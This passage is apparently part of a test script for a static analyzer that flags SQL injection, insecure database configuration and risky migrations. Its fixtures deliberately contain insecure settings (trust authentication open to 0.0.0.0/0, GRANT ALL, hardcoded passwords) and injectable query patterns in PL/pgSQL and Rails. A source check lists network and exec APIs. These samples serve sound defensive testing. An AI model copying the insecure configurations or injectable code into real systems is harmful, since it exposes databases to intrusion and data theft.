  "PREPARE stmt FROM 'SELECT id FROM users WHERE id = ?';\nEXECUTE stmt USING @id;",
];
for (const [i, code] of PARAMETERIZED.entries()) {
  const found = ids(code).filter((r) => DYNAMIC.includes(r));
  check(`parameterized form ${i + 1} not flagged dynamic`,
    found.length === 0, `got [${found.join(",")}]`);
}

/* ---- secure project: zero findings ---- */
const secureProject = analyzeSqlProject([
  F("schema.sql",
    "CREATE TABLE users (id bigint PRIMARY KEY, name text, password_hash text);\n" +
    "ALTER TABLE users ENABLE ROW LEVEL SECURITY;\n" +
    "CREATE POLICY user_isolation ON users USING (id = current_setting('app.user')::bigint);\n" +
    "GRANT SELECT, INSERT, UPDATE ON users TO app_role;\n" +
    "SELECT id, name FROM users WHERE id = $1;\n"),
  F("pg_hba.conf",
    "hostssl all app_user 10.0.0.0/8 scram-sha-256\nlocal all postgres peer\n"),
  F("postgresql.conf",
    "listen_addresses = 'localhost'\nssl = on\npassword_encryption = scram-sha-256\nlog_statement = 'ddl'\n"),
  F(COMPOSE, COMPOSE_DB +
    "    ports:\n      - \"127.0.0.1:5432:5432\"\n" +
    "    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD}\n"),
  F("backup.sh", SAFE_BACKUP),
]);
check("secure database project has zero findings",
  secureProject.findings.length === 0,
  secureProject.findings.map((f) => f.ruleId).join(","));

/* ---- vulnerable project + secret redaction ---- */
const vulnProject = analyzeSqlProject([
  F("schema.sql",
    "CREATE USER app WITH PASSWORD 'Str0ngPass123';\n" +
    "GRANT ALL PRIVILEGES ON app.* TO 'app'@'%';\n" +
    "SELECT * FROM users WHERE password = 'hunter2secret';\n" +
    "DROP TABLE legacy_users;\n"),
  F("pg_hba.conf", "host all all 0.0.0.0/0 trust\n"),
  F(COMPOSE,
    "services:\n  db:\n    image: postgres:latest\n    ports:\n      - \"5432:5432\"\n    environment:\n      POSTGRES_PASSWORD: Str0ngPass123\n"),
  F("db/migrate/V9__cleanup.sql",
    "ALTER TABLE users DROP COLUMN legacy_flag;\nTRUNCATE TABLE sessions;\n"),
]);
const vulnIds = vulnProject.findings.map((f) => f.ruleId);
for (const rule of ["SQL-120", "SRC-041", "SQL-115",
    "DBCFG-205", "DBCFG-206", "DBCFG-227", "DBCFG-228",
    "DBCFG-230", "MIG-301", "MIG-303"]) {
  check(`vulnerable project flags ${rule}`,
    vulnIds.includes(rule), `got [${vulnIds.join(",")}]`);
}
const vulnJson = JSON.stringify(vulnProject);
check("fixture passwords never appear in findings",
  !vulnJson.includes("Str0ngPass123") &&
  !vulnJson.includes("hunter2secret"));
check("project details carry dialect/groups/limitations",
  Boolean(vulnProject.details?.databaseGroups) &&
  /never executed/.test(vulnProject.details?.limitations ?? "") &&
  vulnProject.details?.sqlRules === String(SQL_RULES.length));

/* ---- imported advisory intel (DBCFG-240) ---- */
const intel = [{
  product: "postgres", affected: "<14", id: "TEST-ADVISORY-1",
  title: "fixture advisory (test-only, not a real CVE)",
  source: "test fixture", published: "2026-01-01",
  fixedVersion: "14.0",
}];
const oldDb = [F(COMPOSE,
  "services:\n  db:\n    image: postgres:13.2\n")];
check("DBCFG-240 matches imported intel + stated version",
  cfgIds(oldDb, { intel }).includes("DBCFG-240"));
check("DBCFG-240 silent without imported intel",
  !cfgIds(oldDb).includes("DBCFG-240"));
check("DBCFG-240 silent on fixed version",
  !cfgIds([F(COMPOSE, COMPOSE_DB)], { intel })
    .includes("DBCFG-240"));
check("sqlVersionAffected range logic",
  sqlVersionAffected("13.2", "<14") &&
  !sqlVersionAffected("16.4", "<14") &&
  sqlVersionAffected("8.0.30", ">=8.0,<8.0.31"));

/* ---- ORM audit + correlation (reuse, never duplicate) ---- */
check("ORM audit covers 12 engine groups, all tested",
  ORM_AUDIT.length === 12 &&
  ORM_AUDIT.every((o) => o.tested && o.ruleIds.length > 0 &&
    o.note.length > 0));
const ormSpec = {
  id: "RAILS-204", ruleId: "RAILS-204", category: "sql-injection",
  severity: "HIGH", confidence: 80, language: "ruby",
  analyzerVersion: "2.0.0", referenceValue: "app/models/user.rb",
  line: 7, column: 3, evidence: "where(\"name = '#{x}'\")",
  explanation: { bn: "x", en: "x" },
  remediation: { bn: "x", en: "x" },
  verification: "POTENTIAL", cwe: "CWE-89",
};
const sqlSpec = {
  ...ormSpec, id: "SQL-101", ruleId: "SQL-101",
  language: "sql", referenceValue: "proc.sql", line: 3,
};
const correlation = correlateDatabaseFindings(
  [ormSpec, ormSpec, sqlSpec]);
check("correlation dedupes exact duplicates",
  correlation.deduped.length === 2);
check("correlation groups CWE-89 across SQL + ORM",
  correlation.groups.some((g) => g.cwe === "CWE-89" &&
    g.count === 2 && g.ruleIds.includes("RAILS-204") &&
    g.ruleIds.includes("SQL-101")));
check("correlation counts ORM findings separately",
  correlation.ormFindings === 1);
const correlatedProject = analyzeSqlProject(
  [F("proc.sql",
    "CREATE FUNCTION f(t text) RETURNS void AS $$ BEGIN EXECUTE 'SELECT * FROM users WHERE name = ''' || t || ''''; END; $$ LANGUAGE plpgsql;\n")],
  { externalSpecs: [ormSpec] });
check("project correlates external ORM finding once",
  correlatedProject.findings.filter(
    (f) => f.ruleId === "RAILS-204").length === 1 &&
  correlatedProject.details?.ormFindings === "1");

/* ---- options: disable / suppress / custom declarative ---- */
const grantAll = "GRANT ALL PRIVILEGES ON app.* TO 'app'@'10.0.0.5';";
check("disabledRules honored",
  !ids(grantAll, "input.sql", { disabledRules: ["SRC-041"] })
    .includes("SRC-041"));
check("suppression honored",
  !ids(grantAll, "input.sql", {
    suppressions: [{ ruleId: "SRC-041", file: "input.sql",
      justification: "test" }],
  }).includes("SRC-041"));
check("custom declarative rule matched, never executed",
  ids("SELECT pg_sleep(1);", "input.sql", {
    customRules: [{ id: "CUSTOM-1", pattern: "pg_sleep",
      message: "no sleep in prod" }],
  }).includes("CUSTOM-1"));

/* ---- malformed / oversized / redaction helpers ---- */
check("malformed SQL labelled partial parse, no crash",
  ids("SELECT FROM WHERE ((( ;;;").includes("SQL-153") ||
  ids("FROBNICATE THE WIDGETS;").includes("SQL-153"));
let tooLarge = false;
try {
  analyzeSource("SELECT 1;\n".repeat(60000), "sql", "big.sql");
} catch (e) { tooLarge = /too-large/.test(String(e)); }
check("oversized source rejected by size cap", tooLarge);
check("sqlRedact hides connection-string password",
  !sqlRedact("postgres://app:Str0ngPass123@db.example/app")
    .includes("Str0ngPass123"));
check("file classification helpers",
  isSqlSourceFile("a/b.sql") && isSqlConfigFile("pg_hba.conf") &&
  isSqlMigrationFile("db/migrate/V2__x.sql") &&
  !isSqlSourceFile("app.rb"));

/* ---- source.ts integration ---- */
const viaSource = analyzeSource(
  "DROP TABLE users; GRANT ALL ON *.* TO 'x'@'%';",
  "sql", "a.sql");
check("analyzeSource SQL keeps preserved SRC IDs",
  viaSource.findings.some((f) => f.ruleId === "SRC-040") &&
  viaSource.findings.some((f) => f.ruleId === "SRC-041") &&
  viaSource.details?.sqlRules === String(SQL_RULES.length));
const viaConfig = analyzeSource(
  "host all all 0.0.0.0/0 trust\n", "sql", "pg_hba.conf");
check("analyzeSource routes pg_hba.conf to config analysis",
  viaConfig.findings.some((f) => f.ruleId === "DBCFG-205"));
check("detectLanguage still detects SQL content",
  detectLanguage("SELECT * FROM users", "") === "sql");
const mixed = await analyzeProject([
  { name: "schema.sql", text: "GRANT ALL ON app.* TO 'app'@'%';\n" },
  { name: "pg_hba.conf", text: "host all all 0.0.0.0/0 trust\n" },
  { name: "docker-compose.yml",
    text: "services:\n  db:\n    image: postgres:latest\n    ports:\n      - \"5432:5432\"\n" },
  { name: "app.rb",
    text: "class UsersController < ApplicationController\n  def index\n    @users = User.where(\"name = '#{params[:name]}'\")\n  end\nend\n" },
], { mode: "deep" });
const mixedIds = mixed.findings.map((f) => f.ruleId);
check("mixed project scans SQL + config + ORM together",
  mixedIds.includes("SRC-041") && mixedIds.includes("DBCFG-205") &&
  mixedIds.includes("DBCFG-227") &&
  mixed.details?.sqlRules === String(SQL_RULES.length) &&
  /CWE-89/.test(mixed.details?.databaseGroups ?? ""),
  `got [${mixedIds.join(",")}] groups=${mixed.details?.databaseGroups}`);

/* ---- count surfaces stay in sync ---- */
const registrySql = ANALYZER_REGISTRY.find(
  (a) => a.languageId === "sql");
check("registry SQL method + rule count synced",
  registrySql?.ruleCount === SQL_RULES.length &&
  /Phase 54/.test(registrySql?.method ?? "") &&
  /never executed/.test(registrySql?.method ?? ""));
const catalog = builtinRuleCatalog();
const catalogSql = catalog.find((f) => f.family === "SQL");
const catalogSrc = catalog.find((f) => f.family === "SRC");
check("research catalog SQL family synced",
  catalogSql?.count === SQL_RULES.length &&
  /Phase 54/.test(catalogSql?.note ?? ""));
check("research SRC note: all 16 AST incl Bash Phase 55",
  /all 16 languages AST-based/.test(catalogSrc?.note ?? "") &&
  /Phase 55/.test(catalogSrc?.note ?? ""));
check("i18n tool description: 16 AST languages incl SQL+Bash",
  /all 16 languages/.test(UI2.toolSourceDesc.en) &&
  /SQL/.test(UI2.toolSourceDesc.en) &&
  /Bash/.test(UI2.toolSourceDesc.en) &&
  /১৬/.test(UI2.toolSourceDesc.bn));

/* ---- reports ---- */
const report = analyzeSql(
  "GRANT ALL PRIVILEGES ON app.* TO 'app'@'%';\n" +
  "CREATE USER app WITH PASSWORD 'Str0ngPass123';\n",
  "report.sql");
const json = JSON.parse(sqlReportJson(report));
check("JSON report structure + redaction",
  json.report.includes("SQL") &&
  json.result.findings.length >= 2 &&
  !JSON.stringify(json).includes("Str0ngPass123"));
const sarif = JSON.parse(sqlReportSarif(report));
check("SARIF 2.1.0 structure (official validator offline)",
  sarif.version === "2.1.0" &&
  sarif.runs[0].tool.driver.rules.length >= 2 &&
  sarif.runs[0].results.every((r) =>
    r.ruleId && r.locations[0].physicalLocation.region
      .startLine >= 1));
check("CSV report header + rows",
  sqlReportCsv(report).startsWith("ruleId,severity,cwe") &&
  sqlReportCsv(report).includes("SRC-041"));
check("HTML report contains findings + limitations",
  sqlReportHtml(report).includes("SRC-041") &&
  sqlReportHtml(report).includes("never executed"));
const pdf = sqlReportPdf(report);
check("PDF report is a real PDF",
  new TextDecoder().decode(pdf.slice(0, 5)) === "%PDF-" &&
  pdf.length > 500);

/* ---- architecture: no execution / no DB connection ---- */
const engineSource = readFileSync(
  new URL("./src/sql.ts", import.meta.url), "utf8");
check("engine has no network/DB/exec APIs",
  !/\bfetch\s*\(|XMLHttpRequest|WebSocket|child_process|node:net|node:http|eval\s*\(|new Function/.test(
    engineSource));

/* ---- benchmark (measured) ---- */
const benchFiles = [];
for (let i = 0; i < 30; i++) {
  benchFiles.push(F(`schema_${i}.sql`,
    "CREATE TABLE users (id bigint PRIMARY KEY, name text, password_hash text);\n" +
    "GRANT SELECT, INSERT ON users TO app_role;\n" +
    "SELECT id, name FROM users WHERE id = $1;\n" +
    "UPDATE users SET name = $1 WHERE id = $2;\n"));
}
benchFiles.push(F("pg_hba.conf",
  "hostssl all app_user 10.0.0.0/8 scram-sha-256\n"));
benchFiles.push(F(COMPOSE, COMPOSE_DB +
  "    ports:\n      - \"127.0.0.1:5432:5432\"\n"));
const bench = benchmarkSql(benchFiles);
check("benchmark measured",
  bench.files === 32 && bench.loc > 100 &&
  bench.parseMs >= 0 && bench.analyzeMs >= 0 &&
  bench.configMs >= 0);
console.log(
  `benchmark: files=${bench.files} loc=${bench.loc} ` +
  `parse=${bench.parseMs}ms analyze=${bench.analyzeMs}ms ` +
  `config=${bench.configMs}ms findings=${bench.findings}`);
console.log(
  `fixture matrix: sql ${sqlPos}/${SQL_FIXTURES.length} positive, ` +
  `${sqlSafe}/${SQL_FIXTURES.length} safe; config ` +
  `${cfgPos}/${CONFIG_FIXTURES.length}+${cfgSafe}/` +
  `${CONFIG_FIXTURES.length}; migration ` +
  `${migPos}/${MIG_FIXTURES.length}+${migSafe}/` +
  `${MIG_FIXTURES.length}; DBCFG-240 intel pos/neg/no-intel`);
console.log(
  `rules=${SQL_RULES.length} cwe=${cweCount} categories=${catCount}`);
console.log(`phase54: ${pass} passed, ${fail} failed`);
if (failures.length) {
  console.log("FAILURES:\n" + failures.join("\n"));
  process.exit(1);
}
